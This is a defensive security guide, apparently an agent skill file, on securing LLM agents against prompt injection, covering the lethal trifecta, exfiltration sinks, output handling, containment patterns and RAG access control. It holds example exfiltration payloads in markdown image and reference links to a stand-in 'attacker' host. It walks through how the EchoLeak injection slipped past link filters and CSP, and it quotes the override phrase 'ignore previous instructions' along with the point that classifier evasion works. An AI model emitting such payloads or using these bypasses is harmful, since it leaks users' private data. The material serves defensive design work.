---
name: security-ai-llm
parent: security-core
description: "Securing LLM agents: the lethal trifecta, exfil sinks that survive naive fixes, and the design patterns that actually contain prompt injection."
metadata: {"player-one": {"emoji": "🤖", "always": false}}
disable-model-invocation: true
---

# AI / LLM application security

security-core owns the trust boundary. The LLM-specific reality: **an LLM cannot reliably separate instructions from data.** Every retrieved doc, email, tool result, web page, calendar invite, file name, and image alt-text is untrusted input that can carry instructions. No system prompt, delimiter, or classifier changes this — it's a property of the architecture, not a bug to patch.

## The lethal trifecta — the design test that matters

An agent is exploitable for data theft when it combines all three: **(1) access to private data, (2) exposure to untrusted content, (3) a channel to communicate externally.** Remove any one leg and exfiltration dies. Use this as a gate on every agent design — if a feature adds the third leg to a context that has the other two, that's the decision point, not a code-review nitpick. Most "AI security incidents" are just this trifecta closed by accident.

## Exfil sinks — and why the obvious fix doesn't hold

The model doesn't need to "send" anything; it just emits markup the client renders. Real bypasses, learned the hard way:
- **Markdown/HTML images** `![](https://attacker/x?d=SECRET)` — the browser auto-fetches on render. Zero-click. (EchoLeak, M365 Copilot, CVSS 9.3.)
- **Reference-style markdown** `[a]: https://attacker/?d=SECRET` — filters that strip inline `[text](url)` miss the reference form. EchoLeak got out exactly this way.
- **CSP alone is not enough.** EchoLeak proxied through a *CSP-allowlisted* domain (Teams' `urlp` preview API) to reach the attacker. An allowlisted open redirect / preview-fetcher re-opens the channel.
- Detection classifiers (Prompt Shields / XPIA) are **probabilistic** — Microsoft's own stance is "we do not rely on blocking all injections." Evasion via benign-sounding phrasing (no "ignore previous instructions") routinely slips past. Treat classifiers as one layer, never the guarantee.

Deterministic blocks that do hold: render LLM output as plain text or strip active content; allowlist link/image egress to first-party domains only (and audit those for open redirects); show full URLs before navigation.

## Insecure output handling — the other half

LLM output flowing into `exec`/`eval`, dynamic SQL, shell, or a code interpreter is RCE-by-design. Guardrails buried in libraries get bypassed by obfuscation. The fix is not a better guard — **eliminate the sink**: map model intent to a fixed set of pre-approved parameterized functions; never interpolate model text into an interpreter.

## Containment > detection — use the named patterns

You cannot make a general agent safe by prompting; you constrain it. Once an agent ingests untrusted input, it must be structurally unable to trigger consequential actions. Practitioner patterns, by increasing capability:
- **Action-Selector** — agent picks a tool but never sees its output. Injection has no return path.
- **Plan-Then-Execute** — fix the tool-call plan *before* touching untrusted content; outputs can't redirect which actions fire.
- **Dual-LLM / CaMeL** — a privileged LLM that never sees tainted data, plus a quarantined LLM that handles it only as opaque variables; a capability-tracking interpreter enforces data-flow policy. CaMeL is the current strongest published approach (~67% solved on AgentDojo *with* provable containment for the rest).

Keep a human in the loop for the consequential step (draft-then-send, not auto-send).

## RAG: the index inherits the worst permissions

The real RAG failure is access control, not relevance. Ingestion commonly uses one over-privileged read token, collapsing per-user authorization — every user effectively queries everyone's data. Source ACLs that were wrong at the source get baked in, and revocations lag the index (stale-access window). Enforce per-user authorization *at query time* against live ACLs; don't trust the embedding store as the boundary.

## Excessive agency (OWASP LLM 2025, expanded)

Three independent dials, each a least-privilege violation: excessive **functionality** (tools beyond the task), excessive **permissions** (tool runs with broader rights than needed), excessive **autonomy** (high-impact action with no human gate). 80% of orgs report agents already acting out of scope — scope tools narrowly and per-task.

Go deeper: Simon Willison, ["Design Patterns for Securing LLM Agents against Prompt Injections"](https://simonwillison.net/2025/Jun/13/prompt-injection-design-patterns/) (six patterns + lethal trifecta). Johann Rehberger's [Embrace The Red](https://embracethered.com/) for the live exfil-channel catalogue.
